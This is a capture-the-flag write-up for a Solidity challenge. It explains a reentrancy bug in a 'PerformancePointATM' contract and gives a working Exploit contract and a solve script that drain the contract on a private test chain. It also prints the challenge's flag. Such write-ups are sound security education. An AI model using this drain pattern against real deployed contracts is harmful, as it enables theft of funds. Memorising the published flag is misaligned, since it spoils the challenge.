# PP Farming — Blockchain (100 pts)

**Flag:** `SEKAI{3Z_re3ntr4ncy_atTack5}` *(revealed by the instancer's "Get flag" once `isSolved()` returns `true` on-chain)*

## Challenge

> I found a new way to PP farm, surely nothing could go wrong!
>
> First solver gets a $100 bounty :)

The challenge provides a private blockchain instance (Foundry/Anvil, chain-id 31337) with:
- An RPC endpoint
- A funded player private key (~1000 ETH)
- The address of a deployed `PerformancePointATM` contract seeded with **10 ETH**

The win condition is `isSolved()` returning `true`; once it does, the instancer's "Get flag" button reveals `SEKAI{3Z_re3ntr4ncy_atTack5}`.

## Recon

Two Solidity source files in the handout:

**`PerformancePointATM.sol`** — the target contract:

```solidity
contract PerformancePointATM {
    mapping(address => uint256) public scores;

    constructor() payable {}

    function donatePP(address _to) public payable {
        scores[_to] = scores[_to] + msg.value;
    }

    function withdrawPP() public {
        uint256 score = scores[msg.sender];
        require(score > 0, "Nothing to withdraw");
        (bool result, ) = msg.sender.call{value: score}("");
        require(result, "Transfer failed");
        scores[msg.sender] = 0;         // <-- zeroed AFTER the external call
    }

    function isSolved() view public returns (bool) {
        return address(this).balance == 0;
    }

    receive() external payable {}
}
```

**`Deploy.s.sol`** — seeds the ATM with exactly 10 ETH on deployment.

First read of `withdrawPP()` immediately flags the bug: the external `msg.sender.call` fires **before** `scores[msg.sender]` is zeroed. This is the canonical reentrancy pattern.

## Vulnerability / key insight

### Classic reentrancy (checks-effects-interactions violation)

The safe order for any function that sends ETH then updates state is:
1. **Check** — `require(score > 0)`
2. **Effect** — zero the balance (`scores[msg.sender] = 0`)
3. **Interact** — transfer ETH

`withdrawPP()` reverses steps 2 and 3: it *interacts* (low-level `.call`) while the mapping entry still holds the original value, then *effects* the zero. Any contract whose `receive()` or `fallback()` calls `withdrawPP()` again before step 3 is reached will see the same non-zero `score`, withdraw again, and so on recursively — limited only by gas and the ATM's balance.

**Why the guard matters.** The final recursive call must not try to withdraw when the ATM balance is exactly 0, because the `.call{value: score}("")` would fail, `require(result)` would revert, and the whole transaction would unwind. The attacker must stop re-entering the moment the balance would drop below the payout amount.

**Why deposit amount = divisor of the seed.** Using 1 ETH as the deposit means every call to `withdrawPP()` pays out exactly 1 ETH. The ATM starts at 10 ETH (seed) + 1 ETH (deposit) = 11 ETH; 11 calls of 1 ETH each drains it to exactly 0. Any divisor of 10 works; 1 ETH is the simplest.

**The constructor gotcha.** If the reentrancy hook (`receive()`) is written in the same contract that initiates the attack, the attack **cannot be launched from the constructor**. Solidity deploys runtime code only after the constructor returns — until then the account holds no code, and the ATM's `.call` hits a codeless address that cannot re-enter. The fix is to split deploy and attack: deploy the contract first, then call a separate `attack()` function once the runtime is live.

## Exploitation

### Step 1 — Write the Exploit contract

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface IATM {
    function donatePP(address _to) external payable;
    function withdrawPP() external;
    function isSolved() external view returns (bool);
}

contract Exploit {
    IATM public atm;
    uint256 public chunk;
    address public owner;

    constructor(address _atm) {
        atm = IATM(_atm);
        owner = msg.sender;
    }

    // Attack must be a post-deploy call — receive() is not live until
    // the constructor returns (runtime code not yet installed).
    function attack() external payable {
        chunk = msg.value;                          // 1 ether
        atm.donatePP{value: msg.value}(address(this));
        atm.withdrawPP();                           // kick off the reentrant drain
        require(atm.isSolved(), "not drained");
        (bool ok, ) = owner.call{value: address(this).balance}("");
        require(ok, "refund failed");
    }

    receive() external payable {
        // Re-enter only while another full chunk remains in the ATM.
        // Stop exactly at 0 — avoids the require(result) revert on the
        // final call that would try to pay out from an empty contract.
        if (address(atm).balance >= chunk) {
            atm.withdrawPP();
        }
    }
}
```

### Step 2 — Deploy and attack with `solve.sh`

```bash
#!/usr/bin/env bash
# Fill from the launched instance:
#   RPC=...   PK=0x...   ATM=0x...
set -euo pipefail
: "${RPC:?set RPC}" "${PK:?set PK}" "${ATM:?set ATM}"
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"

echo "[*] balance before:"; cast balance "$ATM" --rpc-url "$RPC"

# 1) Deploy Exploit(ATM) — receive() must be live BEFORE the attack (not in ctor).
#    NOTE: --constructor-args must come LAST (forge 1.7.1 variadic clap bug).
EXP=$(forge create --rpc-url "$RPC" --private-key "$PK" --broadcast --json \
  "$HERE/Exploit.sol:Exploit" \
  --constructor-args "$ATM" | sed -n 's/.*"deployedTo":"\([^"]*\)".*/\1/p')
echo "[*] Exploit deployed at: $EXP"

# 2) attack{value: 1 ether}() — deposits 1 ETH then reentrant-drains to 0.
cast send "$EXP" "attack()" --value 1ether --rpc-url "$RPC" --private-key "$PK"

echo "[*] balance after:"; cast balance "$ATM" --rpc-url "$RPC"
echo "[*] isSolved:"; cast call "$ATM" "isSolved()(bool)" --rpc-url "$RPC"
```

### Live execution trace (2026-06-27)

| Item | Value |
|---|---|
| Chain-id | 31337 (Anvil) |
| ATM address | `0x4760fCC922b81066B7c9bb000D9dB94Cf0E7128b` |
| Player address | `0x53dF622D601d575d111BcB9Cab43b75382F0E67f` |
| Exploit deployed | `0xe308A5E21D41BC760f69DddFc543D0f17373fE76` |
| Deploy tx | `0xf20657e325ff4dbf033e19906d712f8402d9ff96e8e124d12e4fdd9a91adbf52` |
| Attack tx | `0xe3e421db5b5aebbc8a66193692cb1fe0cfc7de50f48d8b91ce2a337f2f3455a7` |
| ATM balance before | 10 ETH |
| ATM balance after | 0 |
| `isSolved()` | `true` |

The attack completed in block 3. `isSolved()` returned `true`; the instancer's "Get flag" then revealed the flag.

## Flag + lesson

`SEKAI{3Z_re3ntr4ncy_atTack5}` — revealed by the instancer "Get flag" once `isSolved()` is `true`.

**Why it worked:** `withdrawPP()` violates the checks-effects-interactions pattern — it transfers ETH before zeroing state. A reentrant `receive()` replays the withdrawal for each 1-ETH chunk until the ATM's balance hits exactly 0, at which point the guard in `receive()` breaks the recursion cleanly.

**Reusable lesson:** When auditing any Solidity function that sends ETH (or makes an external call), verify that all state mutations happen *before* the call, not after. The canonical defence is either (a) follow checks-effects-interactions strictly, or (b) apply a reentrancy guard (`ReentrancyGuard` / a locked boolean). Any CEI inversion in a function that external-calls back to `msg.sender` is exploitable the moment the caller is a contract with a malicious `receive()`/`fallback()`.
